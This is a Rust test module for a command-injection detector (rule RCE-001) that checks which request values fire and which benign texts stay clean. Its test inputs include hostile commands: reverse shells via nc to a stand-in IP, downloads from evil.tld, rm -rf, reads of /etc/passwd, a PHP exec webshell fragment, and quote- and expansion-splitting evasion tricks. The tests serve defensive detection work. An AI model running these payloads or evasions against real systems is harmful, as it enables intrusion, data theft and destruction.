            ("", r#"{"cmd":"foo;rm -rf /var/www"}"#),
            ("", r#"{"cmd":"x; cat /etc/passwd"}"#),
            ("", r#"{"cmd":"a|nc -e /bin/sh 1.2.3.4 4444"}"#),
            ("", r#"{"cmd":"index.php;wget http://evil.tld/s.sh"}"#),
        ] {
            let ctx = make_ctx(query, body);
            assert!(
                checker.check(&ctx).is_some(),
                "command injection must still fire: {query:?} {body:?}"
            );
        }
    }

    /// `x && rm -rf /` — the Lane1 gap this narrowing closes: a destructive
    /// command reached through a separator that has a space in front of it.
    #[test]
    fn spaced_chain_into_destructive_command_is_detected() {
        let checker = RceCheck::new();
        for body in [
            r#"{"cmd":"x && rm -rf /"}"#,
            r#"{"cmd":"x | base64 -d"}"#,
            r#"{"cmd":"x ; curl -o /tmp/p http://evil.tld/p"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_some(), "destructive chain must fire: {body}");
        }
    }

    /// Backtick substitution: an injected value fires, a markdown code span
    /// with a non-shell word does not.
    #[test]
    fn backtick_substitution_narrowed_to_injected_values() {
        let checker = RceCheck::new();
        let hit = make_ctx("", r#"{"cmd":"`id`"}"#);
        assert!(checker.check(&hit).is_some(), "injected backtick must fire");
        let miss = make_ctx("", "the `README.md` file and `MyClass::run()` helper");
        assert!(checker.check(&miss).is_none(), "prose code span must not fire");
    }

    /// `$( … )` narrowing: substitution fires, jQuery / prose do not.
    #[test]
    fn subshell_narrowed_to_tight_form() {
        let checker = RceCheck::new();
        let hit = make_ctx("cmd=$(cat /etc/passwd)", "");
        assert!(checker.check(&hit).is_some(), "command substitution must fire");
        let miss = make_ctx("", r#"{"q":"cost is $ (USD)"}"#);
        assert!(checker.check(&miss).is_none(), "spaced dollar-paren must not fire");
    }

    /// `exec(` still catches a PHP webshell but not a JS method call.
    #[test]
    fn exec_call_ignores_method_invocation() {
        let checker = RceCheck::new();
        let hit = make_ctx("", r#"{"x":"exec($_GET['c'])"}"#);
        assert!(checker.check(&hit).is_some(), "php exec() must fire");
        let miss = make_ctx("", r#"{"x":"const m = pattern.exec(input);"}"#);
        assert!(checker.check(&miss).is_none(), "js .exec() must not fire");
    }

    /// Tool names mentioned in tickets and API documentation are not
    /// invocations. (`curl https://…` is the single most common body an
    /// API-docs product receives.)
    #[test]
    fn tool_names_in_documentation_are_allowed() {
        let checker = RceCheck::new();
        for body in [
            r#"{"doc":"curl https://api.example.com/v1/users -H 'Accept: application/json'"}"#,
            r#"{"doc":"wget https://cdn.example.com/pkg.tar.gz to fetch the bundle"}"#,
            r#"{"note":"run the powershell script on the build agent"}"#,
            r#"{"note":"cmd.exe crashed on the CI runner"}"#,
            r#"{"state":"nc","tag":"e-learning"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(
                checker.check(&ctx).is_none(),
                "tool name in prose must not fire: {body}"
            );
        }
    }

    /// …but the invocation shapes of those same tools must still fire.
    #[test]
    fn tool_invocations_still_detected() {
        let checker = RceCheck::new();
        for body in [
            r#"{"cmd":"a;curl -sk -o /tmp/p https://evil.tld/p"}"#,
            r#"{"cmd":"a|wget https://evil.tld/s.sh"}"#,
            r#"{"cmd":"powershell -nop -w hidden -enc SQBFAFgA"}"#,
            r#"{"cmd":"cmd.exe /c whoami"}"#,
            r#"{"cmd":"C:\\Windows\\System32\\cmd.exe"}"#,
            r#"{"cmd":"nc 1.2.3.4 4444 -e /bin/sh"}"#,
            r#"{"cmd":"nc -l -p 4444"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_some(), "tool invocation must fire: {body}");
        }
    }

    #[test]
    fn interpreter_without_exec_flag_is_allowed() {
        // A bare interpreter name with no exec flag is not command injection on
        // its own and must not fire this rule.
        let checker = RceCheck::new();
        let ctx = make_ctx("lang=bash&level=beginner", "");
        assert!(checker.check(&ctx).is_none());
    }

    fn rule_of(query: &str, body: &str) -> Option<String> {
        RceCheck::new().check(&make_ctx(query, body)).and_then(|r| r.rule_id)
    }

    /// A short command behind a lone `|` fires when the token in front of the
    /// pipe looks like the value an injection is appended to, or when the pipe
    /// opens the value.
    #[test]
    fn lone_pipe_before_short_command_behind_a_value_is_detected() {
        for (query, body) in [
            ("host=127.0.0.1|id", ""),
            ("", "127.0.0.1|id"),
            ("", r#"{"host":"10.0.0.1|ls"}"#),
            ("file=report.txt|cat", ""),
            ("host=example.com| id", ""),
            ("path=/var/tmp|ls", ""),
            ("host=|id", ""),
            ("", r#"{"cmd":"|php"}"#),
        ] {
            assert_eq!(
                rule_of(query, body).as_deref(),
                Some("RCE-001"),
                "lone pipe must fire: {query:?} {body:?}"
            );
        }
    }

    /// The same shape behind a plain word or a pipe-delimited list is a field
    /// list, as before.
    #[test]
    fn lone_pipe_after_a_word_stays_clean() {
        for query in ["sort=name|id", "cols=name|ls", "x=| id |", "fields=id|name|email"] {
            assert!(rule_of(query, "").is_none(), "field list must not fire: {query}");
        }
    }

    /// A line break is a command separator for every command class.
    #[test]
    fn newline_separator_is_detected() {
        for body in [
            "127.0.0.1\nid",
            "127.0.0.1\r\nid",
            "host=10.0.0.1\nwhoami",
            "x=1\ncat /etc/hosts",
            "1\nls -la",
            "1\nnc 10.0.0.9 4444",
            "example.com\ncurl http://evil.tld/x",
            "\nid",
            "host=\nuname -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "newline-separated command must fire: {body:?}"
            );
        }
    }

    /// Multi-line text puts a line break after every line; none of these is a
    /// command line behind an injected value.
    #[test]
    fn multi_line_text_stays_clean() {
        for body in [
            "Skills:\npython\nruby\nperl",
            "Animals:\ncat\ndog",
            "Hello\ncat food is on sale",
            "Hi team,\ncurl is failing on the build box",
            "metadata:\n  id: 5\n  name: demo",
            "{\n  \"host\": \"10.0.0.1\",\n  \"id\": 7,\n  \"ls\": [1, 2]\n}",
            "version 2\ncurl: (7) Failed to connect",
            "Steps to reproduce:\ncd /srv/app\nls -la",
            "order=42\ncat litter, large bag",
        ] {
            assert!(rule_of("", body).is_none(), "multi-line text must not fire: {body:?}");
        }
    }

    /// Quote splitting: the shell joins the pieces back into one word.
    #[test]
    fn quote_split_commands_are_detected() {
        for (query, body) in [
            ("host=127.0.0.1;w'h'oami", ""),
            ("", "127.0.0.1;c'u'rl http://evil/x"),
            ("", "127.0.0.1;w\"g\"et http://evil/x"),
            ("", "127.0.0.1;n'c' evil 9001"),
            ("", "127.0.0.1;u'n'ame -a"),
            ("", "127.0.0.1;\"w\"hoami"),
            ("", "127.0.0.1;n\\c 10.0.0.9 4444"),
            ("", "127.0.0.1;who^ami"),
            ("", r#"{"cmd":"x;w'h'oami"}"#),
            ("", "127.0.0.1|i''d"),
        ] {
            let hit = RceCheck::new().check(&make_ctx(query, body));
            assert_eq!(
                hit.as_ref().and_then(|r| r.rule_id.as_deref()),
                Some("RCE-001"),
                "quote-split command must fire: {query:?} {body:?}"
            );
        }
    }

    /// Quotes that wrap a whole word (a quoted CSV field, a JSON string) and
    /// lone apostrophes (contractions) are not quote splitting, and removing
    /// them would invent separators and commands the text does not contain.
    #[test]
    fn quoting_that_does_not_split_a_word_stays_clean() {
        for body in [
            "\"name\";\"id\";\"email\"\n\"Ann\";\"7\";\"ann@example.org\"",
            "\"Name\";\"id\";\"O'Brien\"",
            r#"{"delimiter":";","id":42}"#,
            "ok; i'd say yes",
            "Sure; i'd love to, it's fine",
            "rock'n'roll; it's fine",
            "It's the user's choice; I'd say 'yes'.",
        ] {
            assert!(rule_of("", body).is_none(), "quoting must not fire: {body:?}");
        }
    }

    #[test]
    fn shell_quote_removal_is_word_scoped() {
        assert_eq!(without_shell_quoting("plain text").as_deref(), None);
        assert_eq!(without_shell_quoting(";w'h'oami").as_deref(), Some(";whoami"));
        assert_eq!(without_shell_quoting(";n'c' x").as_deref(), Some(";nc x"));
        assert_eq!(without_shell_quoting(";\"w\"hoami").as_deref(), Some(";whoami"));
        assert_eq!(without_shell_quoting("n\\c who^ami").as_deref(), Some("nc whoami"));
        assert_eq!(
            without_shell_quoting(r#"{"q":"x;w'h'oami"}"#).as_deref(),
            Some(r#"{"q":"x;whoami"}"#)
        );
        // Whole-word quotes, lone apostrophes and unpaired quotes stay.
        assert_eq!(without_shell_quoting("\"a\";\"id\"").as_deref(), None);
        assert_eq!(without_shell_quoting("i'd").as_deref(), None);
        assert_eq!(without_shell_quoting("w'h'o'ami").as_deref(), None);
        assert_eq!(without_shell_quoting(";'whoami'").as_deref(), None);
        // Multi-byte text around the removed bytes survives intact.
        assert_eq!(without_shell_quoting("é;c'u'rl ü").as_deref(), Some("é;curl ü"));
    }

    /// Shape 6: a command word wrapped whole in quotes behind a separator,
    /// with an argument, or ending the value (`whoami`, `uname`).
    #[test]
    fn whole_quoted_command_after_a_separator_is_detected() {
        for (query, body) in [
            ("host=192.0.2.1;'whoami'", ""),
            ("host=192.0.2.1;'whoami'&port=80", ""),
            ("", "192.0.2.1;'whoami'"),
            ("", "192.0.2.1;\"uname\" -a"),
            ("", "192.0.2.1;'curl' http://example.invalid/x"),
            ("", "192.0.2.1|'cat' /etc/hosts"),
            ("", "192.0.2.1\n'uname' -a"),
            ("", r#"{"host":"192.0.2.1;'whoami'"}"#),
            // Blanks in front of the separator, as branch (d) allows.
            ("", "192.0.2.1 ;'curl' http://example.invalid/x"),
            ("", "192.0.2.1   &&'whoami'"),
            // A JSON-escaped double quote around the word.
            ("", r#"{"host":"192.0.2.1;\"curl\" http://example.invalid/x"}"#),
            ("", r#"{"host":"192.0.2.1;\"whoami\""}"#),
            ("", r#"{"host":"192.0.2.1 ;\"uname\" -a"}"#),
            // Any run of blanks other than a line break in front of the
            // separator: four or more blanks, a tab run, VT, FF, NBSP.
            ("", "192.0.2.1    ;'curl' http://example.invalid/x"),
            ("", "192.0.2.1\t\t\t\t\t&&'whoami'"),
            ("", "192.0.2.1\x0b;'curl' http://example.invalid/x"),
            ("", "192.0.2.1\x0c ;\"uname\" -a"),
            ("", "192.0.2.1\u{a0};'whoami'"),
            ("", r#"{"host":"192.0.2.1    ;\"curl\" http://example.invalid/x"}"#),
        ] {
            assert_eq!(
                rule_of(query, body).as_deref(),
                Some("RCE-001"),
                "whole-quoted command must fire: {query:?} {body:?}"
            );
        }
    }

    /// A quoted word behind a separator that is not followed by an argument
    /// or the end of the value is a CSV field or prose.
    #[test]
    fn whole_quoted_word_in_text_stays_clean() {
        for body in [
            "x;'whoami' is a command",
            "x;'curl' is a tool",
            "\"tool\";\"curl\"",
            "tool,'curl','wget'",
            "Options: \"bash\"; \"zsh\"; \"fish\"",
            "Use 'curl' or 'wget'; either works.",
            "Item 3 ;'curl' is great",
            r#"{"note":"a ;\"curl\" is a tool"}"#,
            r#"{"csv":"\"tool\";\"curl\"\n"}"#,
            // The same behind a padded separator.
            "x    ;'whoami' is a command",
            "Item 3      ;'curl' is great",
            "name    ;\"id\"    ;\"cat\" food",
            "\"tool\"\t\t;\"curl\"",
        ] {
            assert!(rule_of("", body).is_none(), "quoted word must not fire: {body:?}");
        }
    }

    /// A shell skips blank lines and trailing blanks around a line break.
    #[test]
    fn newline_separator_with_blank_padding_is_detected() {
        for body in [
            "192.0.2.1\n\n\nid",
            "192.0.2.1 \nid",
            "192.0.2.1\t\nid",
            "192.0.2.1\n \nid",
            "192.0.2.1\r\n\r\nuname -a",
            // Any amount of padding, vertical tab and form feed included.
            "192.0.2.1     \nid",
            "192.0.2.1\n\n\n\n\n\n\n\n\n\nid",
            "192.0.2.1\n         id",
            "192.0.2.1\x0b\nid",
            "192.0.2.1\x0c\nid",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "padded newline-separated command must fire: {body:?}"
            );
        }
    }

    /// Blank lines in ordinary multi-line text change nothing.
    #[test]
    fn multi_line_text_with_blank_lines_stays_clean() {
        for body in [
            "Order 42\n\n\nid: 7",
            "Room 101\n\ncat litter",
            "Release 1.2\n\n\nls output below",
            "build 7 \nwhoami returned root",
            "version 2\n\ncurl: (7) Failed to connect",
            "Version 2.0     \n\n\n\n\n\n\n\n\n\nls output below",
            "id=42\n\n\n\n\n\n\n\n\n\ncat litter",
            "x=1.5\n          echo works",
        ] {
            assert!(rule_of("", body).is_none(), "multi-line text must not fire: {body:?}");
        }
    }

    /// A shell skips any number of blanks after a separator and between a
    /// command and its argument, and reads a no-break space or vertical tab in
    /// front of a separator as part of the word before it.
    #[test]
    fn unbounded_blanks_around_the_separator_are_detected() {
        for body in [
            "192.0.2.1;      id",
            "192.0.2.1;      uname -a",
            "192.0.2.1&&      whoami",
            "192.0.2.1;     'whoami'",
            "192.0.2.1;\"uname\"      -a",
            "192.0.2.1\u{a0};id",
            "192.0.2.1\x0b;whoami",
            "192.0.2.1\u{3000}&&uname",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command behind padding must fire: {body:?}"
            );
        }
    }

    /// A separator in front of a line break, blanks other than a line break
    /// around it, and blanks after the command.
    #[test]
    fn separator_before_a_line_break_is_detected() {
        for body in [
            "192.0.2.1;\nid",
            "192.0.2.1;\n\n\nid",
            "192.0.2.1&&\nwhoami",
            "192.0.2.1|\nid",
            "192.0.2.1 ;\r\n  id",
            "=;\nid",
            "192.0.2.1;\u{a0}\nuname -a",
            "192.0.2.1;\n\tid",
            "192.0.2.1\u{a0}\nid",
            "192.0.2.1\u{2003}\nwhoami",
            "192.0.2.1\n      id     -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "command on the line after a separator must fire: {body:?}"
            );
        }
    }

    /// French typography, padded CSV, multi-line lists and positional
    /// parameters in text.
    #[test]
    fn padded_text_lists_and_placeholders_stay_clean() {
        for body in [
            "Bonjour\u{a0}; cat est un chat",
            "note=voir\u{a0};\u{a0}id",
            r#"{"rows":"1    ; cat    ; dog"}"#,
            "col1    ;    col2\n1    ;    id\n",
            "sku=A-100   ; rm 3",
            "x ;cat 5",
            "Item 3      ;   nc 1 2",
            "pets=dog;\ncat;\nfish",
            "Allergies:peanuts;\ncat\n",
            "a=b;\n\nid\n",
            "x=1;\nid = 5",
            "replace with $1foo and $2bar",
            "total=$100;id=5",
            r"s/(\w+)/$1x/g",
        ] {
            assert!(rule_of("", body).is_none(), "text must not fire: {body:?}");
        }
    }

    /// An expansion that expands to nothing splits a word as quotes do.
    #[test]
    fn empty_expansion_split_commands_are_detected() {
        for body in [
            "192.0.2.1;w$@hoami",
            "192.0.2.1;w$*hoami",
            "192.0.2.1;who$()ami",
            "192.0.2.1;who${}ami",
            "192.0.2.1;wh$'o'ami",
            "192.0.2.1;$'whoami'",
            "192.0.2.1;w``hoami",
            "192.0.2.1;w$1hoami",
            "192.0.2.1;w$9hoami",
            // At the start of the word, and in a run of expansions.
            "192.0.2.1;$1whoami",
            "192.0.2.1;$9uname -a",
            "192.0.2.1;w$1$2hoami",
            "192.0.2.1;w$@$1hoami",
            "192.0.2.1;u$1$2name -a",
        ] {
            assert_eq!(
                rule_of("", body).as_deref(),
                Some("RCE-001"),
                "expansion-split command must fire: {body:?}"
            );
        }
    }

    #[test]
    fn empty_expansions_are_removed() {
        for (value, expected) in [
            (";w$@hoami", ";whoami"),
            (";w$*hoami", ";whoami"),
            (";who$()ami", ";whoami"),
            (";who${}ami", ";whoami"),
            (";wh$'o'ami", ";whoami"),
            (";$'whoami'", ";'whoami'"),
            (";w``hoami", ";whoami"),
            (";w$1hoami", ";whoami"),
            (";wh$9oami", ";whoami"),
            (";$1whoami", ";whoami"),
            (";w$1$2hoami", ";whoami"),
            (";w$@$1hoami", ";whoami"),
            ("$1abc", "abc"),
            // `$10` is `$1` followed by `0` to a shell.
            ("Price: $5; total $10", "Price: $5; total 0"),
            ("é$@ü", "éü"),
        ] {
            assert_eq!(without_shell_quoting(value).as_deref(), Some(expected), "{value:?}");
        }
        // Nothing to remove: no expansion, a non-empty one, or a backtick pair
        // that does not sit between two word characters (a code fence).
        for value in [
            "cost: $5",
            "$HOME/x",
            "$(id)",
            "a ``b`` c",
            r#"{"md":"```sh\nls -la\n```"}"#,
            // `$0` is the shell's name; a positional parameter next to a
            // non-word character is a price or a placeholder.
            ";w$0hoami",
            "cost=$1;id=7",
            "Price: $5; total",
            "abc$1",
            "Use $1 and $2 here",
            ";$0whoami",
        ] {
            assert_eq!(without_empty_expansions(value).as_deref(), None, "{value:?}");
        }
        assert!(
            rule_of("", r#"{"md":"```bash\nls -la\n```"}"#).is_none(),
            "a Markdown code fence must not fire"
        );
    }
}
